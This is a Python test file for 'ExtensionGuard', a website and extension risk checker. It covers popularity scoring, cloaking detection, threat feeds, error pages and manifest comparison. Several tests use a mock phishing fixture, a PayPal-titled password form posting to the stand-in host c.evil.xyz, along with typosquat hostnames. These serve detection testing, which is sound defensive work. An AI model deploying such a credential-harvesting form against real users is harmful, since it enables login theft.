import os
import tempfile
import unittest
from unittest.mock import patch

import content_analyzer as ca
import lookalike_checker as lc
import site_signals as ss
import website_review as wr


def page(body, url, ctype="text/html"):
    return {"status": "ok", "http_status": 200, "content_type": ctype, "body": body.encode(), "final_url": url}


def base(host="x.example", **over):
    r = {"url": f"https://{host}", "hostname": host, "score": 0, "risk_level": "Low",
         "findings": [], "recommendations": [], "threat_feeds": [], "redirect_chain": None,
         "live_checks": {"dns": {"status": "resolved"}, "tls": {"status": "valid", "version": "TLSv1.3"},
                         "registration": {"status": "available", "registered_days_ago": 30},
                         "reputation": {"status": "not_configured"}}}
    r.update(over)
    return r


class PopularityTests(unittest.TestCase):
    def test_known_site_and_subdomain_get_evidence(self):
        self.assertEqual(ss.popularity("www.wikipedia.org")["registrable"], "wikipedia.org")
        self.assertEqual(ss.popularity("dawn.com")["points"], 15)
        self.assertIsNotNone(ss.popularity("news.bbc.co.uk"))

    def test_lookalikes_and_unknown_sites_get_nothing(self):
        for host in ("wikipedla.org", "wikipedia.org.evil.xyz", "paypal-login.com", "random-shop.example"):
            self.assertIsNone(ss.popularity(host), host)

    def test_shared_hosting_never_counts(self):
        self.assertIsNone(ss.popularity("evil.github.io"))
        self.assertIsNone(ss.popularity("sites.google.com"))
        self.assertIsNone(ss.popularity("anything.blogspot.com"))

    def test_bundled_list_has_no_hosting_platforms(self):
        for domain in ss.load_popular():
            self.assertFalse(any(domain == f or domain.endswith("." + f) for f in ss.FREE_HOSTING), domain)

    def test_ranked_list_from_environment(self):
        with tempfile.NamedTemporaryFile("w", suffix=".csv", delete=False) as handle:
            handle.write("rank,domain\n7,topsite.example\n50000,mid.example\n900000,tail.example\n")
        try:
            os.environ["EXTENSIONGUARD_TOP_SITES"] = handle.name
            ss.load_popular(reload=True)
            self.assertEqual(ss.popularity("topsite.example")["points"], 18)
            self.assertEqual(ss.popularity("mid.example")["points"], 12)
            self.assertEqual(ss.popularity("www.tail.example")["points"], 6)
            self.assertIn("#7", ss.popularity("topsite.example")["text"])
        finally:
            os.environ.pop("EXTENSIONGUARD_TOP_SITES", None)
            os.unlink(handle.name)
            ss.load_popular(reload=True)

    def test_popular_evidence_lifts_trust_but_not_over_a_phishing_page(self):
        good = base("wikipedia.org")
        wr.enrich(good, allow_external=False)
        self.assertIn("popular", [e["id"] for e in good["evidence"]])
        plain = base("x.example")
        wr.enrich(plain, allow_external=False)
        self.assertGreater(wr.build_review(good)["trust_score"], wr.build_review(plain)["trust_score"])
        # Same host with a credential-stealing page: risk caps the trust score.
        bad = base("wikipedia.org")
        wr.merge_crawl(bad, ca.analyze_site("https://wikipedia.org/", fetch=lambda u, *a: page(
            "<title>PayPal</title><form action='https://c.evil.xyz/p'><input type=password></form>", u)))
        wr.enrich(bad, allow_external=False)
        self.assertLessEqual(wr.build_review(bad)["trust_score"], 59)


class DriversAndUnverifiedTests(unittest.TestCase):
    def test_drivers_are_signed_sorted_and_capped(self):
        r = base("wikipedia.org", findings=[{"title": "Odd thing", "points": 8, "severity": "Low"}], score=8)
        wr.enrich(r, allow_external=False)
        review = wr.build_review(r)
        drivers = review["drivers"]
        self.assertLessEqual(len(drivers), 10)
        self.assertEqual([d["points"] for d in drivers], sorted((d["points"] for d in drivers), reverse=True))
        self.assertIn("risk", {d["kind"] for d in drivers})
        self.assertIn("good", {d["kind"] for d in drivers})

    def test_unverified_lists_each_missing_check(self):
        r = base(live_checks={"dns": {"status": "unavailable"}, "tls": {"status": "skipped"},
                              "registration": {"status": "unavailable"}, "reputation": {"status": "not_configured"}})
        wr.enrich(r, allow_external=False)
        what = [u["what"] for u in wr.build_review(r)["unverified"]]
        self.assertIn("DNS and HTTPS details", what)
        self.assertIn("Domain age", what)
        self.assertIn("Threat databases", what)
        self.assertIn("Page content", what)

    def test_unverified_names_a_failed_feed_but_not_the_ones_that_ran(self):
        feeds = [{"provider": "URLhaus", "status": "not_listed"}, {"provider": "PhishTank", "status": "error"}]
        r = base(threat_feeds=feeds)
        wr.enrich(r, allow_external=False)
        what = [u["what"] for u in wr.build_review(r)["unverified"]]
        self.assertIn("PhishTank", what)
        self.assertNotIn("URLhaus", what)
        self.assertNotIn("Threat databases", what)

    def test_complete_run_has_nothing_unverified(self):
        r = base(threat_feeds=[{"provider": "URLhaus", "status": "not_listed"}])
        wr.merge_crawl(r, ca.analyze_site("https://x.example/", fetch=lambda u, *a: page("<title>Hi</title>", u)))
        wr.enrich(r, allow_external=False)
        self.assertEqual(wr.build_review(r)["unverified"], [])


WORDS = " ".join(f"word{i}" for i in range(80))
OTHER = " ".join(f"other{i}" for i in range(80))


class CloakingTests(unittest.TestCase):
    def test_password_form_only_for_browsers(self):
        f = ca.cloaking_finding(f"<p>{WORDS}</p>", f"<p>{WORDS}</p><form><input type=password></form>")
        self.assertEqual(f["id"], "cloaking")
        self.assertEqual(f["points"], 15)

    def test_completely_different_wording(self):
        self.assertIsNotNone(ca.cloaking_finding(f"<p>{WORDS}</p>", f"<p>{OTHER}</p>"))

    def test_same_page_and_short_pages_are_not_flagged(self):
        self.assertIsNone(ca.cloaking_finding(f"<p>{WORDS}</p>", f"<p>{WORDS}</p>"))
        self.assertIsNone(ca.cloaking_finding("<p>hello there friend</p>", "<p>other words entirely</p>"))
        self.assertIsNone(ca.cloaking_finding("<p>x</p>", ""))

    def test_second_request_only_with_the_real_fetcher(self):
        calls = []

        def fake(url, *a):
            calls.append(url)
            return page("<title>Hi</title>", url)
        result = ca.analyze_site("https://x.example/", fetch=fake)
        self.assertEqual(result["cloaking"], "not_checked")
        self.assertEqual(calls[0], "https://x.example/")

    def test_real_fetcher_path_sends_browser_user_agent_and_flags_cloaking(self):
        seen = []
        original = lc._safe_get

        def routed(url, max_bytes=lc.MAX_PAGE_BYTES, user_agent=None):
            seen.append(user_agent)
            html = (f"<title>Login</title><p>{WORDS}</p><form action='/x'><input type=password></form>"
                    if user_agent else f"<title>Welcome</title><p>{WORDS}</p>")
            return page(html, url)
        lc._safe_get = routed  # analyze_site treats the module's current fetcher as the real one
        try:
            result = ca.analyze_site("https://x.example/", fetch=routed)
        finally:
            lc._safe_get = original
        self.assertEqual(result["cloaking"], "checked")
        self.assertIn(ca.BROWSER_UA, seen)
        self.assertIn("cloaking", [f["id"] for f in result["findings"]])


class ErrorPageAndDateTests(unittest.TestCase):
    def setUp(self):
        import app as application
        self.application = application
        application.app.config.update(TESTING=True)
        self.client = application.app.test_client()

    def test_404_is_a_styled_page_not_the_flask_default(self):
        r = self.client.get("/definitely-not-here")
        self.assertEqual(r.status_code, 404)
        self.assertIn(b"Page not found", r.data)
        self.assertIn(b"ExtensionGuard", r.data)

    def test_wrong_method_is_a_styled_405(self):
        r = self.client.get("/history/clear")
        self.assertEqual(r.status_code, 405)
        self.assertIn(b"be opened this way", r.data)

    def test_api_paths_keep_json_errors(self):
        r = self.client.get("/api/does-not-exist")
        self.assertEqual(r.status_code, 404)
        self.assertTrue(r.is_json)

    def test_stamp_filter(self):
        stamp = self.application.stamp_filter
        self.assertEqual(stamp("2026-11-21T12:09:37.457588+00:00"), "21 Nov 2026, 12:09 UTC")
        self.assertEqual(stamp("garbage"), "garbage")
        self.assertEqual(stamp(None), "")


if __name__ == "__main__":
    unittest.main()


class RiskByCheckTests(unittest.TestCase):
    def test_each_check_has_level_red_flags_and_good_signs(self):
        r = {"url": "https://paypa1-secure-login.top/", "hostname": "paypa1-secure-login.top", "score": 0,
             "risk_level": "Low", "findings": [], "recommendations": [], "threat_feeds": [], "redirect_chain": None,
             "live_checks": {"dns": {"status": "resolved"}, "tls": {"status": "valid"},
                             "registration": {"status": "available", "registered_days_ago": 5},
                             "reputation": {"status": "not_configured"}}}
        wr.merge_crawl(r, ca.analyze_site("https://paypa1-secure-login.top/", fetch=lambda u, *a: page(
            "<title>PayPal</title><form action='https://c.evil.xyz/p'><input type=password></form>", u)))
        wr.enrich(r, allow_external=False)
        review = wr.build_review(r)
        levels = {s["key"]: s["level"] for s in review["stages"]}
        self.assertEqual(levels["content"], "High")
        self.assertIn("Login form sends data to another site", [f["title"] for s in review["stages"] for f in s["red_flags"]])
        for s in review["stages"]:
            self.assertIn(s["level"], {"High", "Medium", "Low", "Not checked"})
            self.assertIn("red_flags", s)
            self.assertIn("good", s)

    def test_good_site_shows_good_signs_and_low_levels(self):
        r = {"url": "https://wikipedia.org/", "hostname": "wikipedia.org", "score": 0, "risk_level": "Low",
             "findings": [], "recommendations": [], "threat_feeds": [], "redirect_chain": None,
             "live_checks": {"dns": {"status": "resolved"}, "tls": {"status": "valid", "version": "TLSv1.3"},
                             "registration": {"status": "available", "registered_days_ago": 8000},
                             "reputation": {"status": "not_configured"}}}
        wr.enrich(r, allow_external=False)
        review = wr.build_review(r)
        self.assertTrue(any(s["good"] for s in review["stages"]))
        self.assertTrue(all(s["level"] in {"Low", "Not checked"} for s in review["stages"]))


class CompareTests(unittest.TestCase):
    def setUp(self):
        import tempfile, database
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        path = os.path.join(self.tmp.name, "t.db")
        database.init_db(path)
        import app as application
        application.app.config.update(EXTENSIONGUARD_DB=path, TESTING=True)
        self.c = application.app.test_client()

    def send(self, a, b):
        import io, re
        token = re.search(r'name="csrf_token" value="([^"]+)"',
                          self.c.get("/tools/compare-extensions").get_data(as_text=True)).group(1)
        return self.c.post("/tools/compare-extensions", data={
            "csrf_token": token, "purpose_profile": "auto",
            "manifest_a": (io.BytesIO(a), "a.json"), "manifest_b": (io.BytesIO(b), "b.json")},
            content_type="multipart/form-data")

    def test_page_loads(self):
        self.assertIn(b"Compare two extensions", self.c.get("/tools/compare-extensions").data)

    def test_compares_two_manifests_and_says_which_is_lower(self):
        notes = b'{"manifest_version":3,"name":"Notes","version":"1","description":"notes","permissions":["storage"]}'
        broad = b'{"manifest_version":3,"name":"Coupons","version":"1","description":"coupons","permissions":["cookies","history","webRequest","tabs"],"host_permissions":["<all_urls>"]}'
        r = self.send(notes, broad)
        self.assertEqual(r.status_code, 200)
        html = r.get_data(as_text=True)
        self.assertIn("Notes is lower risk", html)
        self.assertIn("Side by side", html)
        self.assertIn("plot-svg", html)

    def test_bad_input_is_a_clear_error(self):
        r = self.send(b"not json", b'{"manifest_version":3,"name":"x","version":"1"}')
        self.assertEqual(r.status_code, 400)
        self.assertIn(b"not valid UTF-8 JSON", r.data)

    def test_verdict_never_calls_either_safe(self):
        import app as application
        l = {"name": "A", "score": 10}
        r = {"name": "B", "score": 40}
        title, text, _ = application._compare_verdict(l, r)
        self.assertNotIn("safe", title.lower())
        self.assertIn("not proof", text)
        self.assertEqual(application._compare_verdict({"name": "A", "score": 30}, {"name": "B", "score": 33})[0], "Similar risk")


class CompareToneTests(unittest.TestCase):
    def test_verdict_tones_are_ones_the_banner_knows(self):
        import app as application
        for left, right in (({"name": "A", "score": 5}, {"name": "B", "score": 50}), ({"name": "A", "score": 30}, {"name": "B", "score": 33})):
            tone = application._compare_verdict(left, right)[2]
            self.assertIn(tone, {"low", "medium", "high", "unknown"})


class WhyExplanationTests(unittest.TestCase):
    def build(self, host, html):
        r = {"url": f"https://{host}/", "hostname": host, "score": 0, "risk_level": "Low", "findings": [],
             "recommendations": [], "threat_feeds": [], "redirect_chain": None,
             "live_checks": {"dns": {"status": "resolved"}, "tls": {"status": "valid", "version": "TLSv1.3"},
                             "registration": {"status": "available", "registered_days_ago": 8000},
                             "reputation": {"status": "not_configured"}}}
        wr.merge_crawl(r, ca.analyze_site(f"https://{host}/", fetch=lambda u, *a: page(html, u)))
        wr.enrich(r, allow_external=False)
        return wr.build_review(r)

    def test_risky_site_explains_its_drivers(self):
        review = self.build("paypa1-secure-login.top", "<title>PayPal</title><form action='https://c.evil.xyz/p'><input type=password></form>")
        why = review["why"]
        self.assertIn(str(review["risk_score"]), why["headline"])  # the explanation quotes the real score
        self.assertTrue(why["because"])
        self.assertTrue(any("good sign" in n for n in why["not_safe"]))

    def test_every_check_has_a_reason(self):
        review = self.build("wikipedia.org", "<title>Wiki</title><p>text</p>")
        for st in review["stages"]:
            self.assertTrue(st["why"])
        self.assertTrue(review["why"]["headline"])

    def test_page_renders_why_panel(self):
        import io, tempfile, os, re, database, app as application
        with tempfile.TemporaryDirectory() as d:
            database.init_db(os.path.join(d, "t.db"))
            application.app.config.update(EXTENSIONGUARD_DB=os.path.join(d, "t.db"), TESTING=True)
            c = application.app.test_client()
            token = re.search(r'name="csrf_token" value="([^"]+)"', c.get("/tools/website-checker").get_data(as_text=True)).group(1)
            r = c.post("/tools/website-checker", data={"csrf_token": token, "website_url": "https://paypa1-secure-login.top/"})
            self.assertIn(b"Why this rating", r.data)
            self.assertIn(b"Why it is not fully trusted", r.data)


class ThreatDatabaseTests(unittest.TestCase):
    def base(self, feeds):
        return {"url": "https://x.example/", "hostname": "x.example", "score": 0, "risk_level": "Low",
                "findings": [], "recommendations": [], "threat_feeds": feeds, "redirect_chain": None,
                "live_checks": {"dns": {"status": "resolved"}, "tls": {"status": "valid", "version": "TLSv1.3"},
                                "registration": {"status": "available", "registered_days_ago": 900},
                                "reputation": {"status": "not_configured"}}}

    def test_a_listing_makes_the_threat_check_high(self):
        r = self.base([{"provider": "OpenPhish Community Feed", "status": "listed", "detail": "match", "data_sent": "x"}])
        wr.enrich(r, allow_external=False)
        threats = next(s for s in wr.build_review(r)["stages"] if s["key"] == "threats")
        self.assertEqual(threats["level"], "High")

    def test_unanswered_databases_are_explained_not_shown_as_clean(self):
        r = self.base([{"provider": "PhishTank", "status": "not_configured", "detail": "Not configured.", "data_sent": "-"}])
        wr.enrich(r, allow_external=False)
        threats = next(s for s in wr.build_review(r)["stages"] if s["key"] == "threats")
        self.assertEqual(threats["level"], "Not checked")
        self.assertIn("No threat database answered", threats["summary"])

    def test_openphish_is_on_by_default_and_can_be_turned_off(self):
        import threat_feeds as tf
        with patch.dict(os.environ, {}, clear=False):
            os.environ.pop("EXTENSIONGUARD_OPENPHISH_ENABLED", None)
            self.assertTrue(tf.OpenPhishProvider().configured())
        with patch.dict(os.environ, {"EXTENSIONGUARD_OPENPHISH_ENABLED": "0"}):
            self.assertFalse(tf.OpenPhishProvider().configured())
